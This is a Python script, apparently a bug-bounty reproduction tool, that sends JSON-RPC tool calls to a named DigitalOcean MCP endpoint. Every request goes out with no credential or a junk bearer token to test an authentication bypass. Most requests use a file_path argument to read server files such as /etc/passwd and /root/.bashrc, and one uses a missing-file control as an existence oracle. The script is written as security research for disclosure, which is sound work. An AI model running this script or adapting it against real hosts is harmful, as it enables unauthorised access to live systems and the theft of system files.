"""Re-execute every claim in a draft MCP report; print one line per claim.

Why: a claim you did not run in this session is an assertion, not evidence, and fleets get
patched between sessions (an apex can go 200 -> 401 while siblings stay open). Running this
before writing the report both deletes dead rows and regenerates the reproduction commands.

Usage:
    python mcp-claim-rerun.py > r9.out 2>&1
    # point the report's artifacts table at r9.out

Edit HOST / TOOL / RES / CLAIMS for the case at hand. stdlib only; works where curl is broken.
"""
import json
import ssl
import sys
import time
import urllib.error
import urllib.request

HOST = "genai-evaluation.mcp.digitalocean.com"   # per-service host, not the apex
PATH = "/mcp"
RES = "nutriboost"                                # X-BBP-Researcher handle the user named
TOOL = "genai-model-eval-create-dataset"
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")
CTX = ssl.create_default_context()


def rpc(method, params, bearer="zzz", host=HOST, path=PATH, timeout=45):
    """POST one JSON-RPC call. Returns (status|'ERR', body-or-error-prefix)."""
    body = json.dumps({"jsonrpc": "2.0", "id": 1, "method": method, "params": params}).encode()
    headers = {
        "Content-Type": "application/json",
        "Accept": "application/json, text/event-stream",
        "User-Agent": UA,
        "X-BBP-Researcher": RES,
    }
    if bearer:  # None => deliberately omit, for the baseline row
        headers["Authorization"] = "Bearer " + bearer
    req = urllib.request.Request("https://%s%s" % (host, path), data=body, method="POST", headers=headers)
    try:
        resp = urllib.request.urlopen(req, timeout=timeout, context=CTX)
        raw, status = resp.read(60000), resp.status
    except urllib.error.HTTPError as e:
        raw, status = e.read(20000), e.code
    except Exception as e:  # timeout, TLS, DNS
        return "ERR", "%s: %s" % (type(e).__name__, e)
    return status, " ".join(raw.decode("utf-8", "replace").split())


CLAIMS = [
    # (label, method, params, bearer)  -- bearer=None omits the header
    ("baseline-no-auth", "tools/call", {"name": TOOL, "arguments": {"name": "security-test-ignore-4f2a", "file_path": "/etc/passwd", "file_name": "x.csv"}}, None),
    ("junk-bearer", "tools/call", {"name": TOOL, "arguments": {"name": "security-test-ignore-4f2a", "file_path": "/etc/passwd", "file_name": "x.csv"}}, "zzz"),
    ("read-existing", "tools/call", {"name": TOOL, "arguments": {"name": "security-test-ignore-4f2a", "file_path": "/etc/passwd", "file_name": "x.csv"}}, "zzz"),
    ("control-enoent", "tools/call", {"name": TOOL, "arguments": {"name": "security-test-ignore-4f2a", "file_path": "/etc/bbp_nonexist_4f2a", "file_name": "x.csv"}}, "zzz"),
    ("gate-other-param", "tools/call", {"name": TOOL, "arguments": {"name": "security-test-ignore-4f2a", "file_path": "/etc/passwd"}}, "zzz"),
    ("oracle-jsonl", "tools/call", {"name": TOOL, "arguments": {"name": "security-test-ignore-4f2a", "file_path": "/etc/os-release", "file_name": "x.jsonl"}}, "zzz"),
    ("root-file", "tools/call", {"name": TOOL, "arguments": {"name": "security-test-ignore-4f2a", "file_path": "/root/.bashrc", "file_name": "x.csv"}}, "zzz"),
]


def main():
    print("== host=%s path=%s X-BBP-Researcher=%s tool=%s ==" % (HOST, PATH, RES, TOOL))
    for label, method, params, bearer in CLAIMS:
        status, body = rpc(method, params, bearer=bearer)
        print("[%-18s %-6s] %-4s %s" % (label, "noauth" if bearer is None else "bearer", status, body[:240]))
        sys.stdout.flush()
        time.sleep(0.8)  # stay polite; one request per claim


if __name__ == "__main__":
    main()
